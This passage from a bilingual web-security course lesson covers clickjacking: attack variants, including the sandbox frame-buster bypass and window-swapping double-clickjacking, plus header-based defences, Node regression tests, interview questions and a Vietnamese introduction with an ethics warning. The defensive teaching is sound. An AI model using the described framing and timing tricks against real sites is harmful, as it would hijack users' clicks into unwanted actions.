  <li><strong>Prefilled form + single-click Clickjacking:</strong> If your profile page reads <code>?email=hacker@evil.example</code> from the URL query string and pre-fills the email input, the attacker only needs <em>one hidden click</em> on "Save" to hijack the account. Never pre-fill sensitive security forms from untrusted URL parameters.</li>
  <li><strong>Multi-step Clickjacking:</strong> A single confirmation dialog ("Are you sure?") is not invincible — an attacker builds a mini-game ("Click the 3 moving coins!") that shifts the invisible iframe between clicks so Click 1 hits "Delete account" and Click 2 hits "Yes, confirm". True high-risk confirmation requires re-entering a password, an MFA code, or typing a specific confirmation string.</li>
  <li><strong>Clickjacking + Self-XSS chaining:</strong> Remember Self-XSS (an XSS bug that only fires if the victim types or pastes a payload into their own search/bio box)? On its own, Self-XSS is low impact. Combined with Clickjacking (<strong>drag-and-drop jacking</strong> or <strong>paste-jacking</strong>), the attacker tricks the victim into dragging a fake puzzle piece or pasting text straight into the hidden iframe's vulnerable box — turning an unexploitable Self-XSS into full account takeover!</li>
  <li><strong>OAuth consent-screen Clickjacking:</strong> If an OAuth authorization screen (<code>/oauth/authorize</code>) forgets <code>frame-ancestors 'none'</code>, an attacker frames the "Allow access" button and tricks logged-in users into silently granting the attacker's app full API scopes!</li>
  <li><strong>Double-Clickjacking (timing/window-switch variant — Paulos Yibelo, late 2024):</strong> Disclosed by security researcher <strong>Paulos Yibelo</strong> in late 2024, this variant does <em>not</em> use an <code>&lt;iframe&gt;</code> at all — which means <strong><code>CSP: frame-ancestors 'none'</code> and <code>X-Frame-Options: DENY</code> cannot block it</strong>! Instead, the attacker opens the real target page in an underlying window via <code>window.open</code>, tricks the victim into double-clicking a bait button in the top window, and closes/hides the bait window right after Click 1 so Click 2 lands directly on the real button underneath. Because framing headers cannot stop Double-Clickjacking, high-stakes actions (OAuth approvals, password/email changes, account deletion) must require explicit re-authentication or confirmation rather than a single bare click (paired with short focus/visibility cooldowns on sensitive buttons).</li>
</ol>
<p><strong>How Double-Clickjacking unfolds in 3 steps (Paulos Yibelo, late 2024):</strong></p>
<div class="lz-flow">
  <div class="lz-step"><span class="lz-k">Step 1</span><span class="lz-t">Bait window sits on top</span><span class="lz-d">The attacker opens the real target (such as an OAuth consent screen) in a background window via <code>window.open</code> and places a "Double-click to continue" bait window right over the same coordinates.</span></div>
  <div class="lz-step"><span class="lz-k">Step 2</span><span class="lz-t">Swap to the real page on Click 1</span><span class="lz-d">The instant the victim presses Click 1 (<code>mousedown</code>/<code>click</code>), the bait window closes or moves aside, exposing the real target button underneath.</span></div>
  <div class="lz-step"><span class="lz-k">Step 3</span><span class="lz-t">Click 2 lands on the real button</span><span class="lz-d">Within a few hundred milliseconds, the victim's finger finishes Click 2 directly on the real sensitive button — bypassing <code>frame-ancestors 'none'</code> completely because no iframe was involved.</span></div>
</div>

<h4>How to detect and test Clickjacking (manually + with tools)</h4>
<div class="lz-flow">
  <div class="lz-step"><span class="lz-k">Step 1</span><span class="lz-t">Inspect HTTP headers</span><span class="lz-d">Run <code>curl -I</code> on every HTML route, login page, OAuth consent screen, and <code>4xx</code>/<code>5xx</code> error page. Check for both <code>Content-Security-Policy: frame-ancestors</code> and <code>X-Frame-Options</code>.</span></div>
  <div class="lz-step"><span class="lz-k">Step 2</span><span class="lz-t">Verify visually with a PoC</span><span class="lz-d">Load the target route inside a local iframe (like <code>05-lab-trinh-duyet-cuc-bo.mjs</code>) or use <strong>Burp Suite Clickbandit</strong> to record an interactive multi-click PoC automatically on your test environment.</span></div>
  <div class="lz-step"><span class="lz-k">Step 3</span><span class="lz-t">Test bypasses &amp; edge routes</span><span class="lz-d">Try <code>sandbox="allow-forms"</code> against any JS frame-buster, test nested iframe chains on partner embed routes, and check whether <code>SameSite=None</code> cookies or sibling subdomains bypass cookie protection.</span></div>
  <div class="lz-step"><span class="lz-k">Step 4</span><span class="lz-t">Automate in CI &amp; DAST</span><span class="lz-d">Add <code>node:test</code> header regression tests (Demo 4 below) and run <strong>OWASP ZAP</strong> baseline scans (<a href="/courses/web-security/learn?lessonSlug=sec-10-2-cong-cu">Lesson 10.2</a>), which flag missing anti-clickjacking headers automatically.</span></div>
</div>

<h4>Where Clickjacking fits in Chapter 5</h4>
<div class="lz-map">
  <div class="lz-node"><span class="lz-badge">5.1</span><div class="lz-nbody"><div class="lz-ntitle"><a href="/courses/web-security/learn?lessonSlug=sec-5-1-csrf">CSRF &amp; SameSite</a></div><div class="lz-nsub">Stops forged cross-site requests sent silently in the background.</div></div></div>
  <div class="lz-node"><span class="lz-badge">5.2</span><div class="lz-nbody"><div class="lz-ntitle"><a href="/courses/web-security/learn?lessonSlug=sec-5-2-cors">CORS misconfigurations</a></div><div class="lz-nsub">Stops cross-origin JavaScript from reading your API responses.</div></div></div>
  <div class="lz-node"><span class="lz-badge">5.3</span><div class="lz-nbody"><div class="lz-ntitle">Clickjacking &amp; framing (you are here)</div><div class="lz-nsub">Stops malicious pages from embedding your UI invisibly and hijacking real clicks.</div></div></div>
  <div class="lz-node"><span class="lz-badge">5.4</span><div class="lz-nbody"><div class="lz-ntitle"><a href="/courses/web-security/learn?lessonSlug=sec-5-4-header">Security headers checklist</a></div><div class="lz-nsub">Completes the browser defense header bundle: HSTS, <code>nosniff</code>, <code>Referrer-Policy</code>, and <code>curl</code> verification.</div></div></div>
</div>

<h3>7. Lock it down with automated Clickjacking regression tests</h3>
<p>Never trust manual checks alone — one careless Nginx edit or Spring Security refactor can strip <code>frame-ancestors</code> silently. Run <strong>Demo 4</strong> (<code>chay/sec-5-3-clickjacking/04-test-hoi-quy-clickjacking.mjs</code>) using Node's built-in test runner (<code>node --test</code>) to verify all seven invariants automatically in CI:</p>
<pre><code class="language-javascript"><span class="tok-comment">// Save as chay/sec-5-3-clickjacking/04-test-hoi-quy-clickjacking.mjs</span>
<span class="tok-comment">// Run: node --test chay/sec-5-3-clickjacking/04-test-hoi-quy-clickjacking.mjs</span>

import test from 'node:test';
import assert from 'node:assert/strict';
import { evaluateFramingDecision } from './02-xfo-vs-frame-ancestors.mjs';
import { createFramingHardenedLabFlowApp } from './03-phong-thu-da-lop-clickjacking.mjs';

const app = createFramingHardenedLabFlowApp({
  origin: 'https://app.labflow.vn',
  allowedEmbedPartners: ['https://portal.fpt.edu.vn'],
});

test('1. Sensitive page sends both CSP frame-ancestors none and X-Frame-Options DENY', () =&gt; {
  const res = app.handleRequest({ method: 'GET', path: '/account/settings' });
  assert.equal(res.status, 200);
  assert.match(res.headers['Content-Security-Policy'], /frame-ancestors 'none'/);
  assert.equal(res.headers['X-Frame-Options'], 'DENY');
  assert.match(res.headers['Set-Cookie'], /SameSite=Lax/);
});

test('2. Cross-site iframe request to /account/settings is blocked by server Fetch Metadata and browser CSP', () =&gt; {
  const res = app.handleRequest({
    method: 'GET',
    path: '/account/settings',
    headers: { 'Sec-Fetch-Dest': 'iframe', 'Sec-Fetch-Site': 'cross-site' },
  });
  assert.equal(res.status, 403);
  assert.equal(res.body.error, 'FRAMING_NOT_ALLOWED');

  const verdict = evaluateFramingDecision({
    targetOrigin: app.origin,
    ancestorChain: ['https://free-voucher.example'],
    httpHeaders: res.headers,
  });
  assert.equal(verdict.allowed, false);
});

test('3. Approved partner portal can frame read-only /embed/room-schedule, unapproved origin cannot', () =&gt; {
  const res = app.handleRequest({ method: 'GET', path: '/embed/room-schedule' });
  assert.equal(res.status, 200);

  const okPartner = evaluateFramingDecision({
    targetOrigin: app.origin,
    ancestorChain: ['https://portal.fpt.edu.vn'],
    httpHeaders: res.headers,
  });
  assert.equal(okPartner.allowed, true);

  const fakePartner = evaluateFramingDecision({
    targetOrigin: app.origin,
    ancestorChain: ['https://fake-fpt.example'],
    httpHeaders: res.headers,
  });
  assert.equal(fakePartner.allowed, false);
});

test('4. Nested double-framing chain is rejected when top ancestor is untrusted', () =&gt; {
  const res = app.handleRequest({ method: 'GET', path: '/embed/room-schedule' });
  const nested = evaluateFramingDecision({
    targetOrigin: app.origin,
    ancestorChain: ['https://free-voucher.example', 'https://portal.fpt.edu.vn'],
    httpHeaders: res.headers,
  });
  assert.equal(nested.allowed, false);
  assert.match(nested.enforcedBy, /rejected ancestor https:&#92;/&#92;/free-voucher&#92;.example/);
});

test('5. default-src self alone does NOT protect against framing', () =&gt; {
  const verdict = evaluateFramingDecision({
    targetOrigin: app.origin,
    ancestorChain: ['https://free-voucher.example'],
    httpHeaders: { 'Content-Security-Policy': "default-src 'self'" },
  });
  assert.equal(verdict.allowed, true);
});

test('6. Obsolete ALLOW-FROM and &lt;meta&gt; tags do NOT block framing on modern browsers', () =&gt; {
  const allowFromVerdict = evaluateFramingDecision({
    targetOrigin: app.origin,
    ancestorChain: ['https://free-voucher.example'],
    httpHeaders: { 'X-Frame-Options': 'ALLOW-FROM https://portal.fpt.edu.vn' },
  });
  assert.equal(allowFromVerdict.allowed, true);

  const metaOnlyVerdict = evaluateFramingDecision({
    targetOrigin: app.origin,
    ancestorChain: ['https://free-voucher.example'],
    httpHeaders: {},
    metaTags: { cspFrameAncestors: "frame-ancestors 'none'", xFrameOptions: 'DENY' },
  });
  assert.equal(metaOnlyVerdict.allowed, true);
  assert.equal(metaOnlyVerdict.metaIgnored, true);
});

test('7. Legacy browser without CSP frame-ancestors still blocks via X-Frame-Options DENY', () =&gt; {
  const res = app.handleRequest({ method: 'GET', path: '/account/settings' });
  const legacyVerdict = evaluateFramingDecision({
    targetOrigin: app.origin,
    ancestorChain: ['https://free-voucher.example'],
    httpHeaders: res.headers,
    supportsCspFrameAncestors: false,
  });
  assert.equal(legacyVerdict.allowed, false);
  assert.equal(legacyVerdict.enforcedBy, 'X-Frame-Options: DENY');
});</code></pre>
<p>Real output from running <code>node --test chay/sec-5-3-clickjacking/04-test-hoi-quy-clickjacking.mjs</code>:</p>
<div class="out">✔ 1. Sensitive page sends both CSP frame-ancestors none and X-Frame-Options DENY (1.232375ms)
✔ 2. Cross-site iframe request to /account/settings is blocked by server Fetch Metadata and browser CSP (0.301542ms)
✔ 3. Approved partner portal can frame read-only /embed/room-schedule, unapproved origin cannot (0.165709ms)
✔ 4. Nested double-framing chain is rejected when top ancestor is untrusted (0.097292ms)
✔ 5. default-src self alone does NOT protect against framing (0.080333ms)
✔ 6. Obsolete ALLOW-FROM and &lt;meta&gt; tags do NOT block framing on modern browsers (0.07175ms)
✔ 7. Legacy browser without CSP frame-ancestors still blocks via X-Frame-Options DENY (0.062125ms)
ℹ tests 7
ℹ suites 0
ℹ pass 7
ℹ fail 0
ℹ cancelled 0
ℹ skipped 0
ℹ todo 0
ℹ duration_ms 63.705</div>

<h3>8. How engineering teams do this at work</h3>
<p>On production web teams (including OJT projects and enterprise portals), Clickjacking defense follows a strict PR &amp; architecture checklist:</p>
<ul>
  <li><strong>Deny by default everywhere:</strong> Every HTML route, login page, OAuth consent screen, and error page inherits <code>Content-Security-Policy: frame-ancestors 'none'</code> + <code>X-Frame-Options: DENY</code> from one single middleware/gateway layer.</li>
  <li><strong>Isolate embeddable widgets onto dedicated routes:</strong> When product managers ask "Can partner X embed our calendar?", engineers <em>never</em> relax framing headers globally. They create a dedicated, strictly read-only route (like <code>/embed/*</code>) with an explicit origin allowlist (never <code>frame-ancestors *</code> or <code>frame-ancestors https:</code> on authenticated pages!).</li>
  <li><strong>Zero duplicate header wars:</strong> One owner sets framing headers per route (documented in architecture notes), and staging smoke tests assert the final headers returned <em>through</em> Nginx/Cloudflare — catching dropped Nginx <code>add_header</code> blocks before deploy.</li>
  <li><strong>Roll out carefully on legacy apps:</strong> Before tightening <code>frame-ancestors</code> on an old company intranet, ship <code>Content-Security-Policy-Report-Only: frame-ancestors 'self'; report-to csp-endpoint</code> for 1–2 weeks to discover undocumented partner iframes without breaking business workflows.</li>
</ul>

<p><strong>Right fix vs. fixes that look safe — but are NOT enough:</strong></p>
<table>
  <thead>
    <tr>
      <th>Fix that looks safe (NOT enough!)</th>
      <th>Why it fails in practice</th>
      <th>The right way</th>
    </tr>
  </thead>
  <tbody>
    <tr>
      <td>Relying on CSRF tokens alone</td>
      <td>The victim clicks your real embedded button, so your own page submits a valid CSRF token</td>
      <td>Always send <code>CSP: frame-ancestors 'none'</code> + <code>X-Frame-Options: DENY</code> in addition to CSRF protection</td>
    </tr>
    <tr>
      <td>JavaScript frame-buster (<code>if (top !== self)</code>)</td>
      <td>Instantly defeated by <code>&lt;iframe sandbox="allow-forms"&gt;</code> or <code>sandbox="allow-scripts allow-forms"</code></td>
      <td>Enforce framing rules via HTTP response headers, never client-side JS</td>
    </tr>
    <tr>
      <td><code>Content-Security-Policy: default-src 'self'</code> (no <code>frame-ancestors</code>)</td>
      <td><code>frame-ancestors</code> NEVER inherits from <code>default-src</code>; page remains 100% embeddable</td>
      <td>Explicitly declare <code>frame-ancestors 'none'</code> (or <code>'self'</code> / exact allowlist)</td>
    </tr>
    <tr>
      <td><code>X-Frame-Options: ALLOW-FROM https://partner.example</code></td>
      <td>Obsolete and ignored by modern Chrome, Firefox, Safari, and Edge</td>
      <td>Use <code>Content-Security-Policy: frame-ancestors 'self' https://partner.example</code></td>
    </tr>
    <tr>
      <td>Putting <code>frame-ancestors</code> or <code>X-Frame-Options</code> in a <code>&lt;meta&gt;</code> tag</td>
      <td>Ignored by browsers per W3C CSP and HTML specifications</td>
      <td>Send as real HTTP response headers from Express, Next.js, Nginx, or Spring</td>
    </tr>
    <tr>
      <td>Disabling <code>frameOptions().disable()</code> globally in Spring Boot for H2 console</td>
      <td>Leaves login, admin, and account pages wide open to Clickjacking in production</td>
      <td>Keep <code>deny()</code> globally; restrict H2 console to <code>@Profile("dev")</code> with <code>sameOrigin()</code></td>
    </tr>
  </tbody>
</table>

<p><strong>Verify your own local server's framing headers in 5 seconds with <code>curl -I</code></strong> (illustrative command — replace the URL with your local Express, Next.js, or Spring Boot port):</p>
<pre><code class="language-bash"><span class="tok-comment"># Inspect framing headers returned on both a normal page and a 404 error page</span>
curl -sI http://127.0.0.1:3000/account/settings | grep -iE '^(http/|content-security-policy:|x-frame-options:)'
curl -sI http://127.0.0.1:3000/does-not-exist   | grep -iE '^(http/|content-security-policy:|x-frame-options:)'</code></pre>

<h3>9. What interviewers will ask</h3>
<ol>
  <li><strong>"We already enforce Synchronizer CSRF tokens on every POST route — can our app still be hit by Clickjacking?"</strong><br>
  <em>Concise model answer:</em> Yes! CSRF tokens only defeat forged requests initiated by an external site that cannot read our token. In Clickjacking, the attacker frames our <em>real</em> page invisibly so the victim's mouse click hits our genuine button — and our own page submits its own valid CSRF token. Stopping Clickjacking requires HTTP framing headers (<code>CSP: frame-ancestors 'none'</code> plus <code>X-Frame-Options: DENY</code>), reinforced by <code>SameSite=Lax</code> cookies and <code>Sec-Fetch-Dest</code>.</li>
  <li><strong>"Why should we send <code>CSP: frame-ancestors</code> when <code>X-Frame-Options</code> already exists — and what happens if both headers are present?"</strong><br>
  <em>Concise model answer:</em> <code>frame-ancestors</code> is the modern standard: it supports multiple trusted partner origins (unlike <code>X-Frame-Options</code>, whose <code>ALLOW-FROM</code> directive is obsolete and ignored), checks <em>every</em> ancestor in a nested iframe chain, and supports <code>Report-Only</code> rollout. When both headers are present, modern browsers follow <code>frame-ancestors</code> and ignore <code>X-Frame-Options</code>, while legacy browsers fall back to <code>X-Frame-Options</code>. Remember also that <code>frame-ancestors</code> does <em>not</em> fall back to <code>default-src</code> and cannot be set in a <code>&lt;meta&gt;</code> tag.</li>
  <li><strong>"Why is a JavaScript frame-buster like <code>if (top !== self) top.location = self.location</code> considered insecure?"</strong><br>
  <em>Concise model answer:</em> Because the attacker controls the outer <code>&lt;iframe&gt;</code> element and can simply add <code>sandbox="allow-forms"</code> (disabling JavaScript while still letting HTML forms submit) or <code>sandbox="allow-scripts allow-forms"</code> without <code>allow-top-navigation</code> (running scripts but blocking <code>top.location</code>). Framing restrictions must be enforced by the browser from HTTP response headers before rendering.</li>
</ol>

<h3>🧪 Practice (15–20 min)</h3>
<div class="callout ok">
  <p><strong>Mission — Fix the misconfigured <code>/embed/internal-preview</code> route in LabFlow and lock it with Test #8:</strong> Open <code>chay/sec-5-3-clickjacking/03-phong-thu-da-lop-clickjacking.mjs</code> and look at the <code>// TODO (Practice)</code> block inside <code>createFramingHardenedLabFlowApp</code> → <code>handleRequest</code> for <code>GET /embed/internal-preview</code>. Right now it ships <code>frame-ancestors *</code> with no <code>X-Frame-Options</code> and no Fetch Metadata check — letting any attacker site embed an internal floorplan!</p>
  <ol>
    <li>Run <code>node chay/sec-5-3-clickjacking/01-clickjacking-va-nhung-khung.mjs</code> and <code>node chay/sec-5-3-clickjacking/02-xfo-vs-frame-ancestors.mjs</code> and trace why each case passes or fails. (Optional bonus: run <code>05-lab-trinh-duyet-cuc-bo.mjs</code> and try the opacity slider in Chrome!)</li>
    <li>In <code>chay/sec-5-3-clickjacking/03-phong-thu-da-lop-clickjacking.mjs</code>, update the <code>/embed/internal-preview</code> handler so it sends <code>Content-Security-Policy: default-src 'self'; object-src 'none'; base-uri 'none'; frame-ancestors 'self'</code> and <code>X-Frame-Options: SAMEORIGIN</code>, and returns HTTP <code>403</code> with <code>{ error: 'INTERNAL_PREVIEW_SAME_ORIGIN_ONLY' }</code> whenever <code>isFramedRequest &amp;&amp; fetchSite &amp;&amp; fetchSite !== 'same-origin' &amp;&amp; fetchSite !== 'none'</code>:
<pre><code class="language-javascript">if (method === 'GET' &amp;&amp; path === '/embed/internal-preview') {
  const internalHeaders = {
    'Content-Type': 'text/html; charset=utf-8',
    'Content-Security-Policy': "default-src 'self'; object-src 'none'; base-uri 'none'; frame-ancestors 'self'",
    'X-Frame-Options': 'SAMEORIGIN',
    'X-Content-Type-Options': 'nosniff',
  };
  if (isFramedRequest &amp;&amp; fetchSite &amp;&amp; fetchSite !== 'same-origin' &amp;&amp; fetchSite !== 'none') {
    return { status: 403, headers: internalHeaders, body: { error: 'INTERNAL_PREVIEW_SAME_ORIGIN_ONLY' } };
  }
  return { status: 200, headers: internalHeaders, body: { preview: 'lab-floorplan', internalOnly: true } };
}</code></pre>
    </li>
    <li>Open <code>chay/sec-5-3-clickjacking/04-test-hoi-quy-clickjacking.mjs</code> and add Test #8 verifying that <code>/embed/internal-preview</code> allows framing from <code>['https://app.labflow.vn']</code>, blocks framing from <code>['https://free-voucher.example']</code> (both via <code>evaluateFramingDecision</code> and via legacy <code>supportsCspFrameAncestors: false</code>), and returns HTTP <code>403</code> with <code>INTERNAL_PREVIEW_SAME_ORIGIN_ONLY</code> when sent <code>Sec-Fetch-Dest: iframe</code> and <code>Sec-Fetch-Site: cross-site</code>.</li>
    <li>Run <code>node --test chay/sec-5-3-clickjacking/04-test-hoi-quy-clickjacking.mjs</code> and verify all 8 tests pass.</li>
  </ol>
  <p><strong>Done when:</strong> <code>node --test chay/sec-5-3-clickjacking/04-test-hoi-quy-clickjacking.mjs</code> outputs <code>tests 8</code>, <code>pass 8</code>, <code>fail 0</code>, and you can explain in one sentence why <code>frame-ancestors 'self'</code> + <code>X-Frame-Options: SAMEORIGIN</code> rejects a nested chain <code>evil.example -&gt; app.labflow.vn -&gt; /embed/internal-preview</code>.</p>
</div>

<h3>🗂 Key terms</h3>
<div class="kv-grid">
  <div class="kv"><span class="k">Clickjacking / UI Redressing</span><span class="v">An attack that overlays a target webpage inside an invisible or disguised frame so the victim unknowingly clicks a sensitive button.</span></div>
  <div class="kv"><span class="k"><code>CSP: frame-ancestors</code></span><span class="v">The modern Content Security Policy HTTP directive declaring which origins may embed a page across the entire ancestor frame chain.</span></div>
  <div class="kv"><span class="k"><code>X-Frame-Options</code></span><span class="v">The legacy HTTP framing header supporting <code>DENY</code> and <code>SAMEORIGIN</code> (with <code>ALLOW-FROM</code> obsolete and ignored by modern browsers).</span></div>
  <div class="kv"><span class="k">Ancestor chain</span><span class="v">Every enclosing frame from the top-level browser tab down to the immediate parent of an embedded page; <code>frame-ancestors</code> validates all of them.</span></div>
  <div class="kv"><span class="k">Frame-busting script</span><span class="v">Old JavaScript (<code>if (top !== self)</code>) trying to break out of an iframe — easily neutralized by <code>&lt;iframe sandbox&gt;</code>.</span></div>
  <div class="kv"><span class="k"><code>&lt;iframe sandbox&gt;</code></span><span class="v">An HTML attribute restricting what an embedded page may do — abused by attackers to disable JS frame-busters while keeping <code>allow-forms</code>.</span></div>
  <div class="kv"><span class="k"><code>Sec-Fetch-Dest</code></span><span class="v">A browser-set Fetch Metadata header revealing the request target (e.g., <code>document</code> vs. <code>iframe</code>) so servers can reject unauthorized framing early.</span></div>
  <div class="kv"><span class="k">Double-Clickjacking</span><span class="v">A timing-based variant using a popup/new window rather than an iframe, swapping windows between two rapid clicks to bypass <code>frame-ancestors</code>.</span></div>
</div>

<h3>📌 Summary</h3>
<ul>
  <li>Clickjacking (CWE-1021) hijacks the victim's real mouse click by floating an invisible <code>&lt;iframe&gt;</code> of your genuine UI over a decoy page — which is why <strong>CSRF tokens do not stop it</strong>.</li>
  <li>Never rely on JavaScript frame-busters (<code>if (top !== self)</code>): a single <code>&lt;iframe sandbox="allow-forms"&gt;</code> attribute completely disables them.</li>
  <li>Make <code>Content-Security-Policy: frame-ancestors 'none'</code> paired with <code>X-Frame-Options: DENY</code> your global HTTP header default across Express, Next.js, Nginx, and Spring Boot (remember: <code>frame-ancestors</code> never inherits from <code>default-src</code>, never works in <code>&lt;meta&gt;</code> tags, and overrides <code>X-Frame-Options</code> in modern browsers).</li>
  <li>Never use obsolete <code>X-Frame-Options: ALLOW-FROM</code>; for legitimate partner widgets, isolate them onto dedicated read-only routes with an explicit <code>frame-ancestors</code> allowlist, and inspect every ancestor in nested chains.</li>
  <li>Stack defense in depth: combine <code>frame-ancestors</code> + <code>X-Frame-Options</code> + <code>SameSite=Lax</code>/<code>Strict</code> cookies + server-side <code>Sec-Fetch-Dest: iframe</code> checks + strong confirmation/re-auth on destructive actions.</li>
  <li>Guard against silent header regressions (such as dropped Nginx <code>add_header</code> blocks or Spring <code>frameOptions().disable()</code>) with automated <code>node:test</code> checks and <code>curl -I</code> verification in CI.</li>
</ul>

<a class="link-card" href="https://cheatsheetseries.owasp.org/cheatsheets/Clickjacking_Defense_Cheat_Sheet.html" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">OWASP Clickjacking Defense Cheat Sheet</span><span class="lc-sub">The authoritative reference on CSP frame-ancestors, X-Frame-Options, SameSite cookies, and why JS frame-busters are obsolete.</span></span>
</a>
<a class="link-card" href="https://portswigger.net/web-security/clickjacking" target="_blank" rel="noopener">
  <span class="lc-ico">🧪</span>
  <span class="lc-body"><span class="lc-title">PortSwigger Web Security Academy — Clickjacking</span><span class="lc-sub">Free interactive labs practicing basic Clickjacking, prefilled forms, frame-buster bypass with sandbox, multi-step clicks, and Clickjacking + DOM XSS.</span></span>
</a>
<a class="link-card" href="https://cwe.mitre.org/data/definitions/1021.html" target="_blank" rel="noopener">
  <span class="lc-ico">🛡️</span>
  <span class="lc-body"><span class="lc-title">MITRE CWE-1021: Improper Restriction of Rendered UI Layers or Frames</span><span class="lc-sub">Official weakness specification used in security audit reports, pentest findings, and scanner alerts for Clickjacking.</span></span>
</a>
<a class="link-card" href="https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/Content-Security-Policy/frame-ancestors" target="_blank" rel="noopener">
  <span class="lc-ico">🌐</span>
  <span class="lc-body"><span class="lc-title">MDN Web Docs — CSP: frame-ancestors</span><span class="lc-sub">Complete browser specification for frame-ancestors syntax, ancestor-chain checks, and why it does not fall back to default-src or work in meta tags.</span></span>
</a>
<a class="link-card" href="https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/X-Frame-Options" target="_blank" rel="noopener">
  <span class="lc-ico">🧱</span>
  <span class="lc-body"><span class="lc-title">MDN Web Docs — X-Frame-Options</span><span class="lc-sub">Exact browser behavior for DENY, SAMEORIGIN, and why ALLOW-FROM is deprecated and ignored by modern browsers.</span></span>
</a>
<a class="link-card" href="https://docs.spring.io/spring-security/reference/servlet/exploits/headers.html" target="_blank" rel="noopener">
  <span class="lc-ico">🍃</span>
  <span class="lc-body"><span class="lc-title">Spring Security Reference — Security HTTP Response Headers</span><span class="lc-sub">Official guide to Spring Security 6 default X-Frame-Options: DENY, frameOptions customization, and CSP header configuration.</span></span>
</a>
<a class="link-card" href="/courses/web-security/learn?lessonSlug=sec-5-4-header" target="_blank" rel="noopener">
  <span class="lc-ico">➡️</span>
  <span class="lc-body"><span class="lc-title">Next lesson: 5.4 — Security headers checklist</span><span class="lc-sub">Complete your browser header shield with HSTS, X-Content-Type-Options: nosniff, Referrer-Policy, and automated curl checks.</span></span>
</a>
<a class="link-card" href="/courses/nginx" target="_blank" rel="noopener">
  <span class="lc-ico">⚙️</span>
  <span class="lc-body"><span class="lc-title">Further reading: Nginx course</span><span class="lc-sub">Master reverse-proxy configuration, add_header inheritance rules, and production TLS hardening on your VPS.</span></span>
</a>
</div>
<div class="ml-vi">
<span class="eyebrow">Chương 5 · Bài 5.3 · CSRF, CORS và clickjacking</span>
<h2>Khi nút giả nấp sau tấm kính trong suốt — Clickjacking, X-Frame-Options và CSP frame-ancestors</h2>
<p class="lead">Ở <a href="/courses/web-security/learn?lessonSlug=sec-5-1-csrf">Bài 5.1</a>, bạn đã chặn kẻ xấu gửi request ngầm bằng token CSRF, và ở <a href="/courses/web-security/learn?lessonSlug=sec-5-2-cors">Bài 5.2</a>, bạn đã khoá không cho script khác nguồn gốc đọc trộm dữ liệu API. Giờ hãy đối mặt với đòn tấn công thứ ba trên trình duyệt — một đòn đi <em>xuyên thẳng qua</em> token CSRF: chuyện gì xảy ra nếu kẻ xấu tải <em>chính trang web thật của bạn</em> vào trong một khung nhúng <code>&lt;iframe&gt;</code> gần như tàng hình, căn nút "Xác nhận huỷ phòng" thật của bạn trùng khít từng pixel lên trên nút giả "Nhận voucher trà sữa 0đ", rồi dụ nạn nhân tự tay bấm? Đó chính là <strong>Clickjacking</strong> (<em>cướp cú bấm</em>, còn gọi là <strong>UI redressing</strong> — <em>ngụy trang giao diện</em>), được phân loại là <strong>CWE-1021</strong> và nằm trong <strong>OWASP Top 10:2025</strong> ở nhóm <strong>A02:2025 Security Misconfiguration</strong> (<em>cấu hình bảo mật sai</em>, trước là <strong>A05:2021</strong>) cùng <strong>A06:2025 Insecure Design</strong> (<em>thiết kế kém an toàn</em>, trước là <strong>A04:2021</strong>). Trong bài này, bạn sẽ thấy tận mắt vì sao token CSRF và đoạn JS tự phá khung đều thất bại, làm chủ <code>Content-Security-Policy: frame-ancestors</code> kết hợp <code>X-Frame-Options</code>, cookie <code>SameSite</code> và <code>Sec-Fetch-Dest</code> trên Node.js/Express, Next.js, Nginx lẫn Spring Boot, rồi khoá chặt mọi luật chống nhúng khung bằng 7 test hồi quy tự động.</p>

<div class="callout warn"><strong>Luật đạo đức đặt lên hàng đầu:</strong> mọi ví dụ Clickjacking và bản lab hai server cục bộ trong bài này chỉ chạy trên chính máy bạn (script Node.js trong RAM hoặc <code>127.0.0.1</code>). Tuyệt đối không nhúng trang web của người khác, cổng thông tin trường hay web production của bạn học vào iframe lừa đảo khi chưa có sự đồng ý bằng văn bản.</div>

<h3>1. Clickjacking là gì — và vì sao token CSRF không chặn được nó</h3>
<p>Bắt đầu bằng một hình ảnh đời thường cực dễ nhớ. Hãy tưởng tượng bạn đi tới một thùng quay thưởng dán tấm biển xanh rất vui mắt: <em>"Bấm vào đây để nhận voucher trà sữa 0đ!"</em>. Thứ bạn không thấy là kẻ gian đã úp sẵn một tấm kính trong suốt lên mặt thùng, và gắn ngay trên mặt tấm kính đó — căn khớp từng milimét lên trên tấm biển xanh — là nút đỏ "Xác nhận chuyển khoản" của chiếc máy tính bảng ngân hàng đang đăng nhập sẵn tài khoản của bạn. Khi ngón tay bạn ấn xuống chỗ chữ "Nhận voucher", ngón tay bạn chạm vào tấm kính tàng hình trước và bấm thẳng vào nút "Xác nhận chuyển khoản" thật!</p>
<p>Trên web, tấm kính trong suốt đó chính là thẻ HTML <code>&lt;iframe&gt;</code> (<em>khung nhúng trang web</em>) được đặt độ mờ <code>opacity: 0.0001</code> (hoặc <code>opacity: 0</code>) cùng lớp xếp chồng <code>z-index</code> cao hơn trang mồi ở bên dưới. Vì HTML mặc định cho phép bất kỳ trang web nào nhúng trang web khác vào <code>&lt;iframe&gt;</code> <em>trừ khi server đích gửi HTTP response header cấm rõ ràng</em>, một kẻ xấu dựng trang <code>https://free-voucher.example</code> có thể nhúng <code>https://app.labflow.vn/account/delete-booking?id=42</code>, căn nút đỏ "Xác nhận huỷ phòng Lab B301" của LabFlow nằm khít lên trên nút xanh "Nhận voucher", rồi chờ sinh viên đang đăng nhập bấm chuột đúng một lần.</p>
<p>Hãy nghĩ tới tình huống thật ở trường hay đồ án SWP391: bạn đang đăng nhập sẵn trang quản lý đặt phòng LabFlow hoặc trang quản trị VPS ở một tab trình duyệt. Một người lạ hoặc bạn cùng nhóm gửi link "vòng quay may mắn / nhận skin game miễn phí" trong nhóm Discord. Bạn mở ra, bấm nút xanh to đùng "Quay ngay", thấy màn hình chẳng có gì xảy ra — nhưng phía sau hậu trường, cú bấm chuột thật của bạn vừa đáp thẳng vào nút "Huỷ lịch phòng lab", "Cấp quyền ứng dụng OAuth" hoặc "Đổi cài đặt tài khoản" bên trong chiếc iframe tàng hình!</p>
